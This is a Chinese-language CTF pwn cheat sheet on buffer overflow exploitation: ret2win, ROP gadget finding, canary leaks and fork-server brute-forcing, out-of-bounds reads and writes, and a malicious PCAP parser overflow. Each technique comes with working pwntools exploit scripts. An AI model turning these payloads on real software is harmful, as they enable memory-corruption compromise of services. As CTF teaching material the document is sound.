# CTF Pwn - 溢出基础

## 目录
- [栈缓冲区溢出](#stack-buffer-overflow)
  - [带参数的 ret2win（magic 值检查）](#ret2win-with-parameter-magic-value-check)
  - [栈对齐（16 字节要求）](#stack-alignment-16-byte-requirement)
  - [根据反汇编计算偏移](#offset-calculation-from-disassembly)
  - [输入过滤（memmem 检查）](#input-filtering-memmem-checks)
  - [查找 Gadgets](#finding-gadgets)
  - [CMP 立即数中的隐藏 gadget](#hidden-gadgets-in-cmp-immediates)
- [结构体指针覆盖（堆菜单题）](#struct-pointer-overwrite-heap-menu-challenges)
- [有符号整数绕过（负数数量）](#signed-integer-bypass-negative-quantity)
- [感知 Canary 的部分溢出](#canary-aware-partial-overflow)
- [通过 stride/rate 泄露的越界读（DiceCTF 2026）](#oob-read-via-striderate-leak-dicectf-2026)
- [在 fork 服务器上逐字节爆破栈 Canary](#stack-canary-byte-by-byte-brute-force-on-forking-servers)
- [全局缓冲区溢出（CSV 注入）](#global-buffer-overflow-csv-injection)
- [协议长度字段栈泄露（EKOPARTY CTF 2016）](#protocol-length-field-stack-bleeding-ekoparty-ctf-2016)
- [未检查 memcpy 长度导致的解析器栈溢出（MetaCTF Flash 2026）](#parser-stack-overflow-via-unchecked-memcpy-length-metactf-flash-2026)
- [栈 Canary 空字节覆盖泄露（CSAW 2017）](#stack-canary-null-byte-overwrite-leak-csaw-2017)
- [空 token 的 strncmp(n=0) MAC 绕过（UCSB iCTF 2018）](#empty-token-strncmpn0-mac-bypass-ucsb-ictf-2018)
- [返回地址 LSB 覆盖 + read() 串联（TUCTF 2018）](#return-address-lsb-overwrite--read-chaining-tuctf-2018)
- [越过一个空字节填充泄露 Canary 尾字节（hxp 2018）](#canary-trailing-byte-leak-via-padding-one-byte-past-null-hxp-2018)
- [仅检查索引的边界检查 + stride 越界写（P.W.N. CTF 2018）](#index-only-bounds-check--stride-oob-write-pwn-ctf-2018)
- [有符号索引负向越界到前面的 GOT（P.W.N. CTF 2018）](#signed-index-negative-oob-to-preceding-got-pwn-ctf-2018)
- [通过单字节覆盖实现 PIE 同页函数跳转（P.W.N. CTF 2018）](#pie-same-page-function-pivot-via-single-byte-overwrite-pwn-ctf-2018)
- [跳过 scanf 格式错误以保留 Canary（nullcon HackIM 2019）](#scanf-format-error-skip-for-canary-preservation-nullcon-hackim-2019)

---

## 栈缓冲区溢出

1. 查找返回地址的偏移：`cyclic 200`，然后 `cyclic -l <value>`
2. 检查保护：`checksec --file=binary`
3. 无 PIE + 无 canary = 直接 ROP
4. 通过格式化字符串或部分覆盖泄露 canary

### 带参数的 ret2win（magic 值检查）

**模式：** win 函数在打印 flag 前会检查参数是否等于 magic 值。

```c
// Common pattern in disassembly
void win(long arg) {
    if (arg == 0x1337c0decafebeef) {  // Magic check
        // Open and print flag
    }
}
```

**利用（x86-64）：**
```python
from pwn import *

# Find gadgets
pop_rdi_ret = 0x40150b   # pop rdi; ret
ret = 0x40101a           # ret (for stack alignment)
win_func = 0x4013ac
magic = 0x1337c0decafebeef

offset = 112 + 8  # = 120 bytes to reach return address

payload = b"A" * offset
payload += p64(ret)        # Stack alignment (Ubuntu/glibc requires 16-byte)
payload += p64(pop_rdi_ret)
payload += p64(magic)
payload += p64(win_func)
```

**查找 win 函数：**
- 在 Ghidra 中搜索 `fopen("flag.txt")` 或类似调用
- 查找没有 XREF 且会检查 magic 参数的函数
- 检查参数比较之后的条件打印/退出模式

### 栈对齐（16 字节要求）

现代 Ubuntu/glibc 要求 `call` 指令之前栈按 16 字节对齐。未对齐的症状：
- 在 `movaps` 指令处出现 SIGSEGV（SSE 要求对齐）
- 在 libc 函数（printf、system 等）内部崩溃

**修复：** 在 ROP 链之前添加额外的 `ret` gadget：
```python
payload = b"A" * offset
payload += p64(ret)        # Align stack to 16 bytes
payload += p64(pop_rdi_ret)
# ... rest of chain
```

### 根据反汇编计算偏移

```asm
push   %rbp
mov    %rsp,%rbp
sub    $0x70,%rsp        ; Stack frame = 0x70 (112) bytes
...
lea    -0x70(%rbp),%rax  ; Buffer at rbp-0x70
mov    $0xf0,%edx        ; read() size = 240 (overflow!)
```

**计算偏移：**
- 缓冲区起始于 `rbp - buffer_offset`（例如 rbp-0x70）
- 保存的 RBP 位于 `rbp`（距缓冲区末尾 0 偏移）
- 返回地址位于 `rbp + 8`
- **总偏移 = buffer_offset + 8** = 112 + 8 = 120 字节

### 输入过滤（memmem 检查）

有些题目使用 `memmem()` 过滤输入以阻止特定字符串：
```python
payload = b"A" * 120 + p64(gadget) + p64(value)
assert b"badge" not in payload and b"token" not in payload
```

### 查找 Gadgets

```bash
# Find pop rdi; ret
objdump -d binary | grep -B1 "pop.*rdi"
ROPgadget --binary binary | grep "pop rdi"

# Find simple ret (for alignment)
objdump -d binary | grep -E "^\s+[0-9a-f]+:\s+c3\s+ret"
```

### CMP 立即数中的隐藏 gadget

带有大立即数的 CMP 指令会编码出有用的字节序列。pwntools 的 `ROP()` 会自动找到它们：

```asm
# Example: cmpl $0xc35e415f, -0x4(%rbp)
# Bytes: 81 7d fc 5f 41 5e c3
#                  ^^ ^^ ^^ ^^
# At +3: 5f 41 5e c3 = pop rdi; pop r14; ret
# At +4: 41 5e c3    = pop r14; ret
# At +5: 5e c3       = pop rsi; ret
```

**何时查看：** 函数很少的小型二进制通常缺少标准 gadget。检查带大立即数的 `cmp`、`mov` 和 `test` 指令 —— 它们的操作数字节可能解码为有用的 gadget。

```python
rop = ROP(elf)
# pwntools finds these automatically
for addr, gadget in rop.gadgets.items():
    print(hex(addr), gadget)
```

## 结构体指针覆盖（堆菜单题）

**模式：** 基于菜单的程序提供 create/modify/delete/view 操作，其结构体同时包含数据缓冲区和指针。modify/edit 函数读取的字节数超过数据缓冲区大小，溢出到相邻的指针字段。

**结构体布局示例：**
```c
struct Student {
    char name[36];      // offset 0x00 - data buffer
    int *grade_ptr;     // offset 0x24 - pointer to separate allocation
    float gpa;          // offset 0x28
};  // total: 0x2c (44 bytes)
```

**利用：**
```python
from pwn import *

WIN = 0x08049316
GOT_TARGET = 0x0804c00c  # printf@GOT

# 1. Create object (allocates struct + sub-allocations)
create_student("AAAA", 5, 3.5)

# 2. Modify name - overflow into pointer field with GOT address
payload = b'A' * 36 + p32(GOT_TARGET)  # 36 bytes padding + GOT addr
modify_name(0, payload)

# 3. Modify grade - scanf("%d", corrupted_ptr) writes to GOT
modify_grade(0, str(WIN))  # Writes win addr as int to GOT entry

# 4. Trigger overwritten function -> jumps to win
```

**GOT 目标选择策略：**
- 确定 `win` 函数内部调用了哪些 libc 函数
- 不要覆盖 `win` 所用函数的 GOT 条目（会导致无限递归/崩溃）
- 优先选择在写入之后、主循环中调用的函数

| win 使用 | 安全的 GOT 目标 |
|----------|-------------------|
| puts, fopen, fread, fclose, exit | printf, free, getchar, malloc, scanf |
| printf, system | puts, exit, free |
| 仅 system | puts, printf, exit |

## 有符号整数绕过（负数数量）

`scanf("%d")` 没有符号检查；负输入可绕过无符号比较。完整细节见 [advanced-exploits.md](advanced-exploits.md#signed-integer-bypass-negative-quantity)。

## 感知 Canary 的部分溢出

在不触碰 canary 的情况下溢出缓冲区与 canary 之间的 `valid` 标志。使用 `./` 作为无操作路径填充以精确控制长度。完整利用链见 [advanced-exploits.md](advanced-exploits.md#canary-aware-partial-overflow)。

## 通过 stride/rate 泄露的越界读（DiceCTF 2026）

**模式（ByteCrusher）：** 一个字符串处理函数以可配置的步长（`rate`）遍历输入缓冲区。当 rate 超过缓冲区大小时，它会跳过空终止符并读取相邻的栈数据（canary、返回地址）。

**栈布局：**
```text
input_buf  [0-31]    <- user input (null at byte 31)
crushed    [32-63]   <- output buffer
canary     [72-79]   <- stack canary
saved rbp  [80-87]
return addr [88-95]  <- code pointer (defeats PIE)
```

**存在漏洞的模式：**
```c
void crush_string(char *input, char *output, int rate, int output_max_len) {
    for (int i = 0; input[i] != '\0' && out_idx < output_max_len - 1; i += rate) {
        output[out_idx++] = input[i];  // rate > bufsize skips past null terminator
    }
}
```

**利用：**
```python
from pwn import *

# Leak canary bytes 1-7 (byte 0 always 0x00)
canary = b'\x00'
for offset in range(73, 80):  # canary at offsets 72-79
    p.sendline(b'A' * 31)     # fill buffer (null at byte 31)
    p.sendline(str(offset).encode())  # rate = offset → reads input[0] then input[offset]
    p.sendline(b'2')           # output length = 2
    resp = p.recvline()
    canary += resp[1:2]        # second char is leaked byte

# Leak return address bytes 0-5 (top 2 always 0x00 in userspace)
ret_addr = b''
for offset in range(88, 94):
    p.sendline(b'A' * 31)
    p.sendline(str(offset).encode())
    p.sendline(b'2')
    resp = p.recvline()
    ret_addr += resp[1:2]

pie_base = u64(ret_addr.ljust(8, b'\x00')) - known_offset
admin_portal = pie_base + admin_offset

# Overflow gets() with leaked canary + computed address
payload = b'A' * 24 + canary + p64(0) + p64(admin_portal)
p.sendline(payload)
```

**何时使用：** 任何以用户控制的步长遍历缓冲区、并以空终止符作为停止条件的函数。

**关键洞察：** 基于 stride 的越界读通过控制哪个偏移落在目标字节上来实现每次迭代泄露一个字节。经过足够多次迭代，可以泄露完整的 canary + 返回地址，从而同时绕过栈 canary 和 PIE。

## 在 fork 服务器上逐字节爆破栈 Canary

**模式：** 服务器为每个连接调用 `fork()`。子进程继承相同的 canary 值。逐字节爆破 canary —— 每个错误的字节都会让子进程崩溃，但父进程会带着相同的 canary 继续运行。

**Canary 结构：** 第一个字节始终是 `\x00`（防止字符串函数泄露）。其余 7 字节是随机的。总计：x86-64 上 8 字节，x86-32 上 4 字节。

**利用：**
```python
from pwn import *

OFFSET = 64  # bytes to canary (buffer size)
HOST, PORT = "target", 1337

def try_byte(known_canary, guess_byte):
    """Send overflow with known canary bytes + one guess. No crash = correct byte."""
    p = remote(HOST, PORT)
    payload = b'A' * OFFSET + known_canary + bytes([guess_byte])
    p.send(payload)
    try:
        resp = p.recv(timeout=1)
        p.close()
        return True   # No crash → byte is correct
    except:
        p.close()
        return False  # Crash → wrong byte

# Byte 0 is always \x00
canary = b'\x00'

# Brute-force bytes 1-7 (only 256 attempts per byte, 7*256 = 1792 total)
for byte_pos in range(1, 8):
    for guess in range(256):
        if try_byte(canary, guess):
            canary += bytes([guess])
            print(f"Canary byte {byte_pos}: 0x{guess:02x}")
            break
    else:
        print(f"Failed at byte {byte_pos}")
        break

print(f"Full canary: {canary.hex()}")

# Now overflow with correct canary + ROP chain
p = remote(HOST, PORT)
payload = b'A' * OFFSET + canary + b'B' * 8 + p64(win_addr)
p.sendline(payload)
```

**前提条件：**
- 服务器必须每个连接 `fork()`（canary 在各子进程之间保持不变）
- 溢出必须能逐字节控制（不能一次性全部读入）
- 崩溃与成功响应可区分（超时、错误消息或连接行为）

**预期尝试次数：** 平均 7 * 128 = 896 次（7 字节 * 每字节平均 128 次猜测）。最多 7 * 256 = 1792 次。

**关键洞察：** `fork()` 在子进程之间保留 canary。顺序爆破 8 字节（7 * 256 = 1792 次尝试）远比同时爆破全部 8 字节（2^56 次尝试）高效。

---

## 全局缓冲区溢出（CSV 注入）

**模式（Spreadsheet）：** 通过额外的 CSV 分隔符溢出相邻全局变量以修改文件名的指针。完整利用模式见 [advanced.md](advanced.md)。

---

## 协议长度字段栈泄露（EKOPARTY CTF 2016）

根据请求头中的长度字段回显数据的自定义网络协议，在长度超过实际发送的数据时可能泄露栈内存（类似 Heartbleed）。

```python
from pwn import *

# Custom protocol: [4-byte magic][1-byte length][payload]
# Server echoes back `length` bytes of the response buffer
# If length > actual payload, server leaks stack/heap memory

io = remote('target.ctf', 1337)

# Normal request: 5 bytes of data, length = 5
# Bleeding request: 5 bytes of data, length = 255
magic = b'\x00\x01\x02\x03'
length_field = b'\xff'  # request 255 bytes back
payload = b'AAAAA'      # only send 5 bytes

io.send(magic + length_field + payload)
leaked = io.recv(255)

# Search leaked memory for flag pattern
if b'flag{' in leaked or b'CTF{' in leaked:
    log.success(f"Flag found in leaked data!")

# Alternatively, search for addresses (libc pointers, stack addresses)
for i in range(0, len(leaked) - 8, 8):
    addr = u64(leaked[i:i+8])
    if 0x7f0000000000 < addr < 0x7fffffffffff:
        log.info(f"Possible libc/stack address at offset {i}: {hex(addr)}")
```

**关键洞察：** 任何服务器使用客户端提供的长度来决定返回多少数据的协议都容易受到过度读取攻击。服务器会越过实际缓冲区读取相邻的栈/堆内存，泄露包括 flag、地址和 canary 在内的敏感数据。

---

## 未检查 memcpy 长度导致的解析器栈溢出（MetaCTF Flash 2026）

**模式（PCAP Trap）：** 自定义文件解析器（例如 PCAP、镜像、归档）分配固定大小的栈缓冲区，但允许输入记录的长度超过缓冲区。`memcpy` 在长度校验之前就把完整记录复制进栈缓冲区，覆盖保存的寄存器和返回地址。

```python
from pwn import *

# Example: PCAP parser with 0x10000 byte stack buffer
# but PCAP packets can specify up to 0x20000 bytes (snaplen)
# memcpy(stack_buf, packet_data, packet_len) has no bounds check

elf = ELF('./pcap_parser')
context.binary = elf

# Step 1: Determine overflow offset
# Buffer is 0x10000 bytes on stack
# After buffer: saved callee-save registers (rbx, r12, ...) then return address
BUF_SIZE = 0x10000
# Offset to saved registers depends on function prologue
# Check disassembly: push rbx; push r12; sub rsp, 0x10000
OFFSET_RBX = BUF_SIZE       # first saved register
OFFSET_R12 = BUF_SIZE + 8   # second saved register
OFFSET_RET = BUF_SIZE + 16  # return address

# Step 2: Craft payload with register restoration
# Callee-saved registers must be valid or the function epilogue crashes
# rbx: point to readable memory (e.g., BSS) to avoid SIGSEGV on dereference
# r12: set to value that exits cleanly (e.g., loop terminator = 1)

bss_addr = elf.bss()         # Readable memory for rbx
win_addr = elf.symbols['win'] # Target function

payload = b'A' * BUF_SIZE
payload += p64(bss_addr)      # rbx -> valid readable address
payload += p64(1)             # r12 = 1 (loop exit condition)
payload += p64(elf.symbols['ret_gadget'])  # ret alignment gadget
payload += p64(win_addr)      # return to win()

# Step 3: Wrap in valid file format container
# For PCAP: valid global header + packet header with large caplen
import struct

# PCAP global header
pcap_header = struct.pack('<IHHIIII',
    0xa1b2c3d4,  # magic number
    2, 4,        # version 2.4
    0,           # thiszone
    0,           # sigfigs
    0x20000,     # snaplen (max packet size - larger than stack buffer!)
    1            # network (LINKTYPE_ETHERNET)
)

# PCAP packet record header
pkt_ts_sec = 0
pkt_ts_usec = 0
pkt_caplen = len(payload)   # captured length = our overflow payload
pkt_origlen = len(payload)

pkt_header = struct.pack('<IIII', pkt_ts_sec, pkt_ts_usec, pkt_caplen, pkt_origlen)

# Build malicious PCAP
pcap_data = pcap_header + pkt_header + payload

with open('exploit.pcap', 'wb') as f:
    f.write(pcap_data)

# Step 4: Send to target
p = remote('target', 1337)
p.send(pcap_data)
p.interactive()
```

**关键洞察：** 自定义文件解析器通常根据“预期的最大大小”分配固定大小的栈缓冲区，但文件格式允许指定更大的记录。`memcpy` 在长度检查之前执行，造成经典的栈溢出。利用时必须把被调用者保存寄存器恢复为有效值 —— 函数 epilogue 会在返回前弹出它们，无效值会在到达返回地址之前导致崩溃。常见要求：`rbx` 必须指向可读内存（使用 BSS），循环计数器寄存器必须满足退出条件。

**被调用者保存寄存器恢复清单：**
1. 确定函数在其 prologue 中压入哪些寄存器（`push rbx`、`push r12` 等）
2. 确定它们在 epilogue 中的恢复顺序（与压入顺序相反）
3. 将 `rbx` 设为任意可读地址（BSS、GOT 或已知的映射页）
4. 将循环计数器（`r12`、`r13`）设为能干净终止任何循环的值
5. 在 win 函数地址之前添加一个 `ret` gadget 以实现 16 字节栈对齐

**何时识别：** 题目涉及自定义二进制文件格式的解析器（PCAP、ELF、镜像、protocol buffer）。解析器使用 `memcpy` 或 `read`，长度字段来自输入。检查缓冲区大小是否小于格式允许的最大长度。

**参考：** MetaCTF Flash CTF 2026 "PCAP Trap"

---

## 栈 Canary 空字节覆盖泄露（CSAW 2017）

**模式：** 栈 canary 总是以空字节结尾（低字节是 `\x00`），以防止基于字符串的泄露。如果一次溢出允许只用非空字符覆盖该空字节，`puts()` 或 `printf("%s")` 就会越过被覆盖的字节继续打印，输出剩余的 7 个 canary 字节。返回到 main 可提供第二个利用阶段，此时完整 canary 已知。

**栈布局：**
```text
[buffer] [canary \x00 XX XX XX XX XX XX XX] [saved rbp] [return addr]
                  ^--- overwrite only this byte with 'A'
                  → puts() now prints: 'A' + 7 canary bytes + (more stack data)
```

**利用：**
```python
from pwn import *

# Stage 1: Overwrite canary's null byte, leak remaining 7 bytes via puts
p.send(b'A' * buf_size + b'B')   # 'B' overwrites the canary's null byte
leak = p.recvline()
# leak[buf_size] = 'B', leak[buf_size+1:buf_size+8] = 7 canary bytes
canary = b'\x00' + leak[buf_size + 1: buf_size + 8]
canary_val = u64(canary)
log.info(f"Leaked canary: {hex(canary_val)}")

# Stage 2: Return-to-main for clean second exploitation
# First stage payload returned to main() — now build full ROP chain
p.send(b'A' * buf_size + canary + p64(0) + p64(win_addr))
```

**为何返回到 main：** 通过覆盖 canary 的空字节泄露 canary 之后，canary 已被破坏 —— 进程在返回时会崩溃。返回到 main（通过第一阶段溢出）可以干净地重置栈帧，并允许第二次输入使用此时已知的 canary 值。

**关键洞察：** canary 的空字节终止符是一个弱点 —— 只覆盖它就能让字符串函数打印出 canary 值。返回到 main 提供了利用泄露 canary 的第二次机会，从而能够构造完整的 ROP 链。

**参考：** CSAW 2017

---

## 空 token 的 strncmp(n=0) MAC 绕过（UCSB iCTF 2018）

**模式：** MAC 或认证 token 检查从用户提供的字段中提取 `n`（比较长度），然后调用 `strncmp(expected, supplied, n)`。当 `n == 0` 时，无论输入是什么 `strncmp` 都返回 0 —— 任何 token 都会被接受。

**存在漏洞的代码：**
```c
int n = atoi(user_len);            // attacker controls length
if (strncmp(expected_mac, user_mac, n) == 0) {
    grant_access();
}
```

**利用：** 发送 token，带 `len=0`（或解析为零的长度字段）和任意 MAC。

**关键洞察：** 任何变长比较器（`strncmp`、`memcmp`、`bcmp`）在零长度输入时都会返回相等。应单独校验长度：拒绝 `n <= 0`，或使用 `CRYPTO_memcmp`/`hmac_equal` 并比较完整的固定大小缓冲区。当长度来自客户端提供的 HMAC 大小或 TLV 头时，也会出现同样的 bug。

**参考：** UCSB iCTF 2018 —— 题解 10009

---

## 返回地址 LSB 覆盖 + read() 串联（TUCTF 2018）

**模式：** `read(0, buf, 0x80)` 恰好越界一个字节写入保存的返回地址（读取大小的 off-by-one）。只覆盖 LSB 会保留高位字节不变，因此你会落在同一函数中靠前几个字节的位置。选择一个指向函数 prologue 内、位于另一个 `read()` 调用之前的字节 —— 它会被再次触发，且参数由攻击者控制。

```python
# Offset 29 in the buffer = saved RIP LSB
payload = b'\x15' * 29     # 0x56555d22 -> 0x56555d15 (inside read() prologue)
p.sendline(payload)

# Second read call now reads into &password with length 0x2b
p.send(p32(0) + p32(password_addr) + p32(0x2b))
```

**关键洞察：** 将单字节 ret 覆盖复用为“再次调用此函数”的原语，往往比完整 ROP 更强，因为你完全绕过了 ASLR —— 你跳转到已经处于已知相对偏移的指令。

**参考：** TUCTF 2018 —— Lisa，题解 12339

---

## 越过一个空字节填充泄露 Canary 尾字节（hxp 2018）

**模式：** glibc 栈 canary 总是以 `0x00` 开头，使得 `strcpy`/`printf("%s")` 立即停止。精确发送 `buf_size + 1` 字节；`puts()` 的回显会越过 canary 的前导空字节并打印出剩余三个字节，让你得到 canary 的 3/4。

```python
p.send(b'A' * (buf_size + 1))
leaked = p.recvline().rstrip(b'\n')
canary = b'\x00' + leaked[buf_size:]     # reconstruct full 4-byte canary
```

**关键洞察：** 让 canary 对字符串操作“安全”的那个字节，也正是使其可被泄露的字节 —— 将它替换为非空字节，回显就会倾泻直到下一个空字节为止的所有内容。

**参考：** hxp CTF 2018 —— poor_canary，题解 12568

---

## 仅检查索引的边界检查 + stride 越界写（P.W.N. CTF 2018）

**模式：** 有漏洞的函数读取索引 `v2`，检查 `v2 <= 0xfc`，并写入 `0xC` 字节到 `array[12 * v2]`。该检查覆盖的是*索引*，而不是*计算出的字节偏移*。选择一个 `v2`，使 `12 * v2` 落在缓冲区之后很远的位置（保存的 RIP、canary、GOT）。

```c
if (v2 <= 0xFC) read(0, &array[12*v2], 0xC);   // bug: stride unchecked
```

设置 `v2 = 0xFB` 可在数组基址之后偏移 `12 * 0xFB = 0xBC4` 处写入 12 字节。

**关键洞察：** 每个“有界索引”检查都必须在比较前乘以元素步长。留意任何 `array[N*idx]` 或按结构体索引的写入，如果检查只针对 `idx`；有效边界是 `max_offset / stride`。

**参考：** P.W.N. CTF 2018 —— Exploitation Class / Kindergarten PWN，题解 12041

---

## 有符号索引负向越界到前面的 GOT（P.W.N. CTF 2018）

**模式：** `if (v5 <= 31) array[v5] = value;` 会被编译为*有符号*比较。传入 `-1`、`-2`……能通过检查并向前面的内存反向写入 —— 通常是 GOT 或相邻的全局结构。

```c
int v5 = atoi(input);     // signed
if (v5 <= 31) table[v5] = new_value;   // writes to table[-N]
```

使用负索引先泄露 libc（`read` GOT），然后用 `system` 覆盖某个空闲的 GOT 条目。

**关键洞察：** 有符号与无符号不匹配的情况无处不在。始终检查声明的类型；带符号索引的 `<= N` 守卫实际范围是 `[INT_MIN..N]`。使用 `-Wsign-conversion` 编译可以在静态阶段捕获此类问题。

**参考：** P.W.N. CTF 2018 —— Kindergarten PWN，题解 12041

---

## 通过单字节覆盖实现 PIE 同页函数跳转（P.W.N. CTF 2018）

**模式：** 二进制是 PIE，但两个函数位于同一个 4 KiB 页中：`fread_callback` 位于 `base + 0x11BC`，`shell()` 位于 `base + 0x11A9`。页内相对偏移由链接器固定，因此只覆盖栈上保存的函数指针的*低字节*即可将 `0xBC` 改写为 `0xA9`，无需任何泄露。

```python
p.send(b'A' * overflow_to_fp + b'\xa9')
```

**关键洞察：** PIE 只随机化页对齐的位。共享同一页的任意两个代码地址仅在低 12 位上不同，因此只要能在编译期间把目标函数落到同一页，单字节覆盖就是一种无需 ASLR 的部分覆盖。

**参考：** P.W.N. CTF 2018 —— Important Service，题解 12041

---

## 跳过 scanf 格式错误以保留 Canary（nullcon HackIM 2019）

**模式（babypwn）：** `coin_count` 按有符号方式比较（`(char)count > 20` 只拒绝正溢出），但按无符号方式迭代（`for (uint8_t i = 0; i < count; ++i)`）。发送 `128` 能通过检查却会循环 128 次，从而越过 20 个槽位的 int 数组、栈 canary、保存的 RBP 和保存的 RIP。标准的“用同一个 bug 泄露 canary”技巧失效了，因为有漏洞的 `printf` 只在溢出循环**之后**才触发。取而代之的是，在 canary 对应的两次迭代中给 scanf 输入一个格式不合法但符合格式前缀的 token，使 scanf 返回错误，**既不消费输入也不写入** —— canary 保持完整，而后续迭代继续越界写入。

```python
from pwn import *

target.sendline('y')
target.sendline('2019')           # name
target.sendline('128')            # unsigned char > 20 passes signed check

# Leak libc via GOT addresses in the first 8 coin slots (%8$s in the format string)
target.sendline(str(0x600FA8))    # free@GOT lower 32 bits
target.sendline(str(0))           # free@GOT upper 32 bits
# ... repeat for puts / setbuf / printf ...

for i in range(14):               # pad to reach canary slot (22 writes in)
    target.sendline('1')
    target.sendline('2')

target.sendline('-')              # "-" matches "%d" prefix but can't be a number
target.sendline('-')              # scanf returns error, leaves canary untouched
target.sendline('0')              # saved libc_csu_init slot - scratch
target.sendline('0')
target.sendline(str(0x400806))    # return address -> main() for stage 2
target.sendline(str(0))
```

**关键洞察：** `scanf("%d", ...)` 会把单独的 `-` 视为格式不匹配 —— 它提前返回，不向目标写入，而且关键的是不消费该 `-` 字节；下一次 scanf 调用将以相同方式失败。使用这个跳过原语，你可以精确选择“固定次数”写循环中哪些迭代真正落到栈上，从而跳过 canary/RBP 槽位到达返回地址。再结合有符号/无符号 char 比较 bug，就能得到大于声明上限的循环次数。

**参考：** nullcon HackIM 2019 —— babypwn，题解 13211
